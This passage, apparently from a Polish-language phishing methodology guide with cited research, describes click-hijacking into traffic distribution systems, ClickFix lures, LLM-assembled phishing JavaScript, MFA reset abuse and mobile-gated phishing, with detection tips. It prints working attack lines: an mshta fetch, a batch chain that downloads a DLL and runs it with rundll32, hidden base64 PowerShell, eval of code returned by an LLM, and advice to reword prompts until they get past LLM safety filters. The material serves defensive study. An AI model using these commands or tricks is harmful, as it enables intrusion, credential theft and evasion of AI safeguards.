Niektóre fałszywe portale z oprogramowaniem pozostawiają widoczny atrybut pobierania `href` wskazujący na **prawdziwy** adres URL GitHub/release, ale przechwytują **pierwszą** interakcję użytkownika za pomocą JavaScriptu i zamiast tego kierują ofiarę do łańcucha **systemu dystrybucji ruchu (TDS)** .<sup>[[9]](#references)</sup>

```javascript
const cachedOpen = window.open;
document.addEventListener(isChromeDesktop() ? "mousedown" : "click", (e) => {
  if (!isEligibleClick(e.target)) return;
  cachedOpen(generateRuntimeURL({referrer: location.href, userDestination: extractClickedLink(e.target)}));
  e.stopImmediatePropagation();
  e.preventDefault();
}, true);
```

Najważniejsze cechy:
- Hook zazwyczaj działa w **fazie przechwytywania** (`true`) na obiekcie `document`, więc uruchamia się przed handlerami witryny.
- Chrome często używa `mousedown` zamiast `click`, aby powiązać przekierowanie z prawidłowym **gestem użytkownika** i zwiększyć szanse na obejście blokady wyskakujących okien.
- Niektóre warianty wstępnie otwierają `about:blank` lub generują kliknięcia `<a target="_blank">` i dopiero później ustawiają adres URL TDS.
- Limity po stronie przeglądarki są często przechowywane w `localStorage`, więc **pierwsze kliknięcie** może doprowadzić do złośliwego oprogramowania, podczas gdy odświeżenia i ponowne próby kierują do wyglądającego niewinnie widocznego odnośnika.
- TDS może filtrować ruch na podstawie strony odsyłającej, domeny wejściowej, GEO, odcisku przeglądarki/urządzenia, kontroli VPN/centrum danych, kontekstu kliknięcia i liczników dla sesji, przez co powtórzenia analityków dają niedeterministyczne wyniki.

Wskazówki dla obrońców:
- Porównaj **wyświetlany** `href` z **rzeczywistym** celem nawigacji generowanym w chwili kliknięcia.
- Szukaj handlerów `document.addEventListener(..., true)`, które wywołują zarówno `preventDefault()`, jak i `stopImmediatePropagation()` w pobliżu `window.open`, `about:blank` lub syntetycznych kliknięć kotwic.
- Traktuj skupiska nowo zarejestrowanych domen do pobierania oprogramowania, które wszystkie ładują ten sam etap CloudFront/JS, jako wysoce charakterystyczny wzorzec zatruwania SEO/TDS.

### <span class="translation-source-anchor" id="clickfix-from-fake-verification-pages--archive-looking-lolbas-fetches"></span>ClickFix na fałszywych stronach weryfikacyjnych + pobieranie LOLBAS podszywające się pod archiwum
Niektóre gałęzie TDS kończą się na fałszywej stronie weryfikacyjnej (w stylu Cloudflare/IUAM), która każe ofierze uruchomić zaufany plik binarny systemu Windows, na przykład:<sup>[[9]](#references)</sup>

```cmd
C:\Windows\SysWOW64\mshta.exe https://example[.]com/navy.7z
```

Notes:
- `mshta.exe` wykonuje **HTA/VBScript znajdujący się na początku odpowiedzi**, nawet jeśli adres URL udaje archiwum `.7z`; dołączone dane archiwum mogą być wyłącznie przynętą.
- Kolejne etapy często nadal fałszywie przedstawiają typ pliku (`.rtf` dla PowerShella, `.asar` dla Pythona, ZIP-y z dołączonymi binariami), a następnie przechodzą do **ręcznego mapowania PE / wykonywania w pamięci**.
- Jeśli reagujesz na jeden z tych łańcuchów, zachowaj **sieć i pamięć z pierwszego udanego uruchomienia**: późniejsze powtórzenia mogą ujawnić jedynie nieszkodliwą ścieżkę instalatora/SFX albo zakończyć się niepowodzeniem, ponieważ udostępnienie ładunku/klucza było powiązane z pierwotną sesją TDS.

### <span class="translation-source-anchor" id="clickfix-dll-delivery-tradecraft-fake-cert-update"></span>Taktyki dostarczania DLL przez ClickFix (fałszywa aktualizacja CERT)
* Przynęta: sklonowany komunikat krajowego CERT z przyciskiem **Aktualizuj** , który wyświetla instrukcje „naprawy” krok po kroku. Ofiary mają uruchomić plik wsadowy, który pobiera bibliotekę DLL i wykonuje ją za pomocą `rundll32`.<sup>[[12]](#references)</sup>
* Zaobserwowany typowy łańcuch poleceń pliku wsadowego:
  ```cmd
  echo powershell -Command "Invoke-WebRequest -Uri 'https://example[.]org/notepad2.dll' -OutFile '%TEMP%\notepad2.dll'"
  echo timeout /t 10
  echo rundll32.exe "%TEMP%\notepad2.dll",notepad
  ```
  * `Invoke-WebRequest` zapisuje ładunek w `%TEMP%`, krótka pauza maskuje wahania sieci, a następnie `rundll32` wywołuje eksportowany punkt wejścia (`notepad`).
* DLL wysyła sygnał z tożsamością hosta i co kilka minut odpytuje serwer C2. Zdalne polecenia są dostarczane jako **zakodowany w base64 kod PowerShell** , uruchamiany w ukryciu i z pominięciem zasad:
  ```powershell
  powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<b64_task>')) | Invoke-Expression"
  ```
  * Dzięki temu zachowana jest elastyczność C2 (serwer może podmieniać zadania bez aktualizowania DLL), a okna konsoli pozostają ukryte. Szukaj procesów potomnych PowerShella uruchomionych przez `rundll32.exe`, które łączą `-WindowStyle Hidden`, `FromBase64String` i `Invoke-Expression`.
* Obrońcy mogą szukać wywołań zwrotnych HTTP(S) w formie `...page.php?tynor=<COMPUTER>sss<USER>` oraz pięciominutowych interwałów odpytywania po załadowaniu DLL.

---

## <span class="translation-source-anchor" id="display-triggered-malvertising-through-rtb"></span>Malvertising wyzwalany wyświetleniem reklamy za pośrednictwem RTB

W przeciwieństwie do sponsorowanego wyniku wyszukiwania, który wymaga kliknięcia, reklama RTB może załadować JavaScript strony trzeciej, gdy jej kreacja jest renderowana w witrynie lub aplikacji. Citizen Lab zaobserwowało tagi reklamowe wywołujące osobny serwer decyzyjny z identyfikatorami reklamowymi. Większość wyświetleń reklam otrzymywała pustą odpowiedź; wybrane wyświetlenia mogły otrzymać kod JavaScript. Dlatego łagodna odpowiedź podczas odtwarzania nie dowodzi, że wszyscy odbiorcy otrzymali tę samą treść.<sup>[[14]](#references)</sup>

To **mechanizm dostarczania**, a nie sam w sobie exploit: wykonanie kodu JavaScript w kontekście renderowania reklamy nie powoduje automatycznej instalacji oprogramowania szpiegującego. Nie ujawniono exploita wykorzystującego lukę w przeglądarce ani systemie operacyjnym, dlatego samo wyświetlenie reklamy lub żądanie do serwera decyzyjnego nie stanowi dowodu infekcji. Informacje o powiązaniu identyfikatorów w targetowaniu RTB znajdziesz w artykule [Modelowanie zagrożeń i separacja tożsamości](../../privacy/threat-modeling-and-identity-separation.md).<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ai-enhanced-phishing-operations"></span>Operacje phishingowe wspomagane przez AI
Atakujący łączą teraz **API modeli LLM i klonowania głosu** , aby tworzyć w pełni spersonalizowane przynęty i prowadzić interakcję w czasie rzeczywistym.

| Warstwa | Przykładowe zastosowanie przez cyberprzestępców |
|-------|-----------------------------|
|Automatyzacja|Generowanie i wysyłanie ponad 100 tys. e-maili/SMS-ów z losowo zmienianą treścią i linkami śledzącymi.|
|Generatywna AI|Tworzenie *unikatowych* e-maili nawiązujących do publicznie znanych fuzji i przejęć oraz żartów z mediów społecznościowych; klonowanie głosu prezesa na potrzeby oszustwa z oddzwanianiem.|
|Agentowa AI|Autonomiczne rejestrowanie domen, przeszukiwanie publicznie dostępnych informacji i tworzenie kolejnych wiadomości, gdy ofiara kliknie, ale nie poda danych logowania.|

**Obrona:**  
• Dodaj **dynamiczne banery** wyróżniające wiadomości wysłane przez niezaufane systemy automatyzacji (na podstawie anomalii ARC/DKIM).  
• Wprowadź **frazy weryfikacyjne oparte na biometrii głosu** w przypadku ryzykownych próśb telefonicznych.  
• Regularnie symuluj przynęty generowane przez AI w ramach programów uświadamiających — statyczne szablony są już przestarzałe.

Zobacz także: nadużycia związane z agentowym przeglądaniem w celu wyłudzania danych logowania:

{{#ref}}
ai-agent-mode-phishing-abusing-hosted-agent-browsers.md
{{#endref}}

Zobacz także: nadużycia, w których agenty AI wykorzystują lokalne narzędzia CLI i MCP (do inwentaryzacji sekretów i ich wykrywania):

{{#ref}}
ai-agent-abuse-local-ai-cli-tools-and-mcp.md
{{#endref}}

## <span class="translation-source-anchor" id="llm-assisted-runtime-assembly-of-phishing-javascript-in-browser-codegen"></span>Wspomagane przez LLM składanie kodu phishingowego JavaScript w czasie działania (generowanie kodu w przeglądarce)

Atakujący mogą dostarczyć HTML wyglądający niewinnie i **generować kod wykradający dane w czasie działania** , prosząc **zaufane API LLM** o kod JavaScript, a następnie wykonując go w przeglądarce (np. za pomocą `eval` lub dynamicznego `<script>`).<sup>[[8]](#references)</sup>

1. **Prompt jako metoda zaciemniania:** umieszczaj w prompcie adresy URL do eksfiltracji i ciągi Base64; iteruj nad treścią, aby omijać filtry bezpieczeństwa i ograniczyć halucynacje.
2. **Wywołanie API po stronie klienta:** po załadowaniu strony kod JS wywołuje publicznie dostępny model LLM (Gemini/DeepSeek itp.) lub serwer proxy CDN; w statycznym HTML znajduje się jedynie prompt/wywołanie API.
3. **Składanie i wykonanie:** połącz odpowiedź i wykonaj ją (kod polimorficzny przy każdej wizycie):

```javascript
fetch("https://llm.example/v1/chat",{method:"POST",body:JSON.stringify({messages:[{role:"user",content:promptText}]}),headers:{"Content-Type":"application/json",Authorization:`Bearer ${apiKey}`}})
  .then(r=>r.json())
  .then(j=>{const payload=j.choices?.[0]?.message?.content; eval(payload);});
```

4. **Wyłudzanie danych/eksfiltracja:** wygenerowany kod personalizuje przynętę (np. parsowanie tokenu LogoKit) i wysyła dane logowania do ukrytego w promptcie punktu końcowego.

**Cechy utrudniające wykrycie**
- Ruch trafia do znanych domen LLM lub renomowanych serwerów proxy CDN; czasami przez WebSockety do zaplecza.
- Brak statycznego ładunku; złośliwy kod JS istnieje dopiero po renderowaniu.
- Niedeterministyczne generowanie tworzy **unikalne** programy wykradające dane dla każdej sesji.

**Pomysły na wykrywanie**
- Uruchamiaj piaskownice z włączoną obsługą JS; wykrywaj **wywołania `eval` w czasie działania oraz dynamiczne tworzenie skryptów na podstawie odpowiedzi LLM**.
- Wyszukuj żądania POST z frontendu do API LLM, po których natychmiast następuje `eval`/`Function` na zwróconym tekście.
- Generuj alerty dotyczące niezatwierdzonych domen LLM w ruchu klienckim oraz następujących po nich żądań POST z danymi logowania.

---

## <span class="translation-source-anchor" id="mfa-fatigue--push-bombing-variant--forced-reset"></span>Wariant zmęczenia MFA / bombardowania powiadomieniami push — wymuszone zresetowanie
Oprócz klasycznego bombardowania powiadomieniami push operatorzy po prostu **wymuszają ponowną rejestrację MFA** podczas rozmowy z działem pomocy, unieważniając istniejący token użytkownika. Każdy kolejny monit logowania wygląda dla ofiary na uzasadniony.

```text
[Attacker]  →  Help-Desk:  “I lost my phone while travelling, can you unenrol it so I can add a new authenticator?”
[Help-Desk] →  AzureAD: ‘Delete existing methods’ → sends registration e-mail
[Attacker]  →  Completes new TOTP enrolment on their own device
```

Monitoruj zdarzenia AzureAD/AWS/Okta, w których **`deleteMFA` + `addMFA`** występują **w ciągu kilku minut z tego samego adresu IP**.



## <span class="translation-source-anchor" id="clipboard-hijacking--pastejacking"></span>Przechwytywanie schowka / pastejacking

Atakujący mogą potajemnie skopiować złośliwe polecenia do schowka ofiary ze skompromitowanej lub podszywającej się pod inną stronę witryny, a następnie nakłonić użytkownika do wklejenia ich w oknie **Win + R**, **Win + X** lub terminala, uruchamiając dowolny kod bez pobierania plików ani załączników.


{{#ref}}
clipboard-hijacking.md
{{#endref}}

## <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Mobilne kampanie phishingowe i dystrybucja złośliwych aplikacji (Android i iOS)


{{#ref}}
mobile-phishing-malicious-apps.md
{{#endref}}

### <span class="translation-source-anchor" id="whatsapp-device-linking-hijack-via-qr-social-engineering"></span>Przejęcie łączenia urządzeń WhatsApp za pomocą socjotechniki z kodem QR
* Strona-przynęta (np. fałszywy „kanał” ministerstwa/CERT) wyświetla kod QR WhatsApp Web/Desktop i instruuje ofiarę, by go zeskanowała, potajemnie dodając urządzenie atakującego jako **połączone urządzenie**.<sup>[[12]](#references)</sup>
* Atakujący natychmiast uzyskuje wgląd w czaty i kontakty, dopóki sesja nie zostanie usunięta. Ofiary mogą później zobaczyć powiadomienie „połączono nowe urządzenie”; obrońcy mogą wyszukiwać nieoczekiwane zdarzenia łączenia urządzeń, które nastąpiły wkrótce po odwiedzeniu niezaufanych stron z kodami QR.

### <span class="translation-source-anchor" id="mobilegated-phishing-to-evade-crawlerssandboxes"></span>Phishing dostępny tylko na urządzeniach mobilnych, omijający roboty indeksujące i piaskownice
Operatorzy coraz częściej uzależniają dostęp do swoich kampanii phishingowych od prostego sprawdzenia urządzenia, aby roboty indeksujące działające na komputerach nie docierały do końcowych stron. Częstym schematem jest krótki skrypt, który sprawdza, czy DOM obsługuje dotyk, i wysyła wynik do punktu końcowego serwera; klientom innym niż mobilne zwracany jest błąd HTTP 500 (lub pusta strona), a użytkownikom urządzeń mobilnych wyświetlana jest pełna kampania.<sup>[[7]](#references)</sup>

Minimalny fragment kodu po stronie klienta (typowa logika):

```html
<script src="/static/detect_device.js"></script>
```

Logika `detect_device.js` (w uproszczeniu):

```javascript
const isMobile = ('ontouchstart' in document.documentElement);
fetch('/detect', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({is_mobile:isMobile})})
  .then(()=>location.reload());
```

Często obserwowane zachowanie serwera:
- Ustawia plik cookie sesji podczas pierwszego ładowania.
- Przyjmuje `POST /detect {"is_mobile":true|false}`.
- Zwraca błąd 500 (lub wartość zastępczą) przy kolejnych żądaniach GET, gdy `is_mobile=false`; wyświetla stronę phishingową tylko wtedy, gdy wartość to `true`.

Wyszukiwanie zagrożeń i heurystyki wykrywania:
- Zapytanie urlscan: `filename:"detect_device.js" AND page.status:500`
- Telemetria internetowa: sekwencja `GET /static/detect_device.js` → `POST /detect` → HTTP 500 dla urządzeń niemobilnych; ścieżki ofiar korzystających z urządzeń mobilnych zwracają 200 wraz z kolejnym kodem HTML/JS.
- Blokuj lub dokładniej analizuj strony, które uzależniają wyświetlaną treść wyłącznie od `ontouchstart` lub podobnych testów urządzenia.

Wskazówki dotyczące obrony:
- Uruchamiaj roboty indeksujące z mobilnymi sygnaturami i włączoną obsługą JS, aby ujawniać treści ukryte za takimi zabezpieczeniami.
- Generuj alerty dotyczące podejrzanych odpowiedzi 500 po `POST /detect` w przypadku nowo zarejestrowanych domen.

## <span class="translation-source-anchor" id="server-gated-camera-checks-in-fake-interviews"></span>Kontrole kamery sterowane przez serwer w fałszywych rozmowach kwalifikacyjnych

Fałszywy portal rekrutacyjny może przedstawiać awarię kamery jako powód do zainstalowania rzekomego sterownika. W jednym z portali przycisk Start sprawdzał dostarczony przez serwer status konta `driverStatus` **przed** wywołaniem `navigator.mediaDevices.getUserMedia()`. Gdy status wynosił zero, pomijał żądanie dostępu do kamery, przez sześć sekund wyświetlał stan sprawdzania, a następnie pokazywał błąd zgodności. Rzeczywiste żądanie dostępu do kamery było zarezerwowane dla kont oznaczonych jako posiadające zainstalowany sterownik. Wideo było opcjonalne, więc awaria stanowiła przynętę, a nie wymóg techniczny.<sup>[[15]](#references)</sup>

Komunikat o błędzie kierował kandydatów na stronę „zalecanej konfiguracji VS Code”. Strona ta wybierała plik do pobrania odpowiedni dla danej platformy na podstawie ciągu identyfikującego przeglądarkę i instruowała kandydata, by uruchomił go lokalnie; pobrany instalator pobierał i uruchamiał program ładujący Node. Samo otwarcie strony kamery nie powodowało jego uruchomienia. Ten sam proces rekrutacyjny oferował również projekt do wykonania w domu z osobnym [wyzwalaczem wtyczki Tailwind działającym podczas kompilacji](../../pentesting-web/dependency-confusion.md#related-pattern-build-time-execution-through-a-project-plugin).<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Generowanie wariantów domen używanych w phishingu (Zeltser)](https://zeltser.com/domain-name-variations-in-phishing/)
- [2] [Wykrywanie phishingu: narzędzia i techniki (0xPatrik)](https://0xpatrik.com/phishing-domains/)
- [3] [Kradzież danych uwierzytelniających i omijanie 2FA za pomocą noVNC (mr.d0x)](https://mrd0x.com/bypass-2fa-using-novnc/)
- [4] [Kradzież sesji i omijanie 2FA za pomocą EvilnoVNC (darkbyte.net)](https://darkbyte.net/robando-sesiones-y-bypasseando-2fa-con-evilnovnc/)
- [5] [Jak zainstalować i skonfigurować DKIM z Postfixem w Debianie Wheezy (DigitalOcean)](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy)
- [6] [Globalny raport Unit 42 o reagowaniu na incydenty w 2025 r. – edycja poświęcona inżynierii społecznej](https://unit42.paloaltonetworks.com/2025-unit-42-global-incident-response-report-social-engineering-edition/)
- [7] [Cichy smishing – infrastruktura phishingowa ukierunkowana na urządzenia mobilne i heurystyki (Sekoia.io)](https://blog.sekoia.io/silent-smishing-the-hidden-abuse-of-cellular-router-apis/)
- [8] [Kolejny obszar ataków z użyciem dynamicznego generowania kodu: wykorzystanie LLM-ów do generowania kodu JavaScript phishingowego w czasie rzeczywistym](https://unit42.paloaltonetworks.com/real-time-malicious-javascript-through-llms/)
- [9] [Podszywanie się, przechwytywanie kliknięć i TDS: kulisy ekosystemu dystrybucji złośliwego oprogramowania](https://research.checkpoint.com/2026/impersonation-click-hijacking-and-tds-inside-a-malware-distribution-ecosystem/)
- [10] [Bitsquatting domeny Windows.com (Remy Hax)](https://remyhax.xyz/posts/bitsquatting-windows/)
- [11] [Przechwytywanie ruchu kierowanego do windows.com firmy Microsoft za pomocą zmiany bitów (BleepingComputer)](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/)
- [12] [Miłość? A może jednak nie: fałszywa aplikacja randkowa jako przynęta w ukierunkowanej kampanii szpiegowskiej w Pakistanie](https://www.welivesecurity.com/en/eset-research/love-actually-fake-dating-app-used-lure-targeted-spyware-campaign-pakistan/)
- [13] [Wskaźniki kompromitacji i próbki ESET GhostChat](https://github.com/eset/malware-ioc/tree/master/ghostchat)
- [14] [Ujawnienie kampanii AdFection: jak Discover-Tech przekształciło reklamy ukierunkowane w kanał dystrybucji najemnego oprogramowania szpiegującego niewymagającego interakcji użytkownika](https://citizenlab.ca/research/how-discover-tech-turned-targeted-ads-into-a-pipeline-for-spyware/)
- [15] [JFrog Security Research – Zakaźna rozmowa kwalifikacyjna – jedna rozmowa dzieli Cię od infekcji](https://research.jfrog.com/post/accurasofthire-fake-interview)
- [16] [Check Point Research — Nie wszystko złoto, co się świeci](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
